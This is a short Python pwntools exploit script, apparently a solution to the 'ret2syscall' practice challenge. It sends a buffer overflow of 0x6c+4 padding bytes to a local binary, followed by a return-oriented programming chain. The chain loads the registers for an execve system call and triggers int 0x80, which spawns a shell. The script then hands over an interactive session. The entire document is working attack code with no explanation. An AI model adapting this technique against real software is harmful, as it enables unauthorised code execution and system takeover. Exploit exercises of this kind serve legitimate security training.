from pwn import *

sh = process('./ret2syscall')

pop_eax_ret_addr = 0x080bb196
eax_value = 0xb
pop_ecx_ebx_ret_addr = 0x0806eb91 
ecx_value = 0x0
ebx_value = 0x080be408
pop_edx_ret_addr = 0x0806eb6a
edx_value = 0x0
int80_addr = 0x08049421

offset = 0x6c + 4
input = offset * b'A' + p32(pop_eax_ret_addr) + p32(eax_value) + p32(pop_ecx_ebx_ret_addr) + p32(ecx_value) + p32(ebx_value) +p32(pop_edx_ret_addr) + p32(edx_value) +p32(int80_addr)
sh.sendline(input)
sh.interactive()
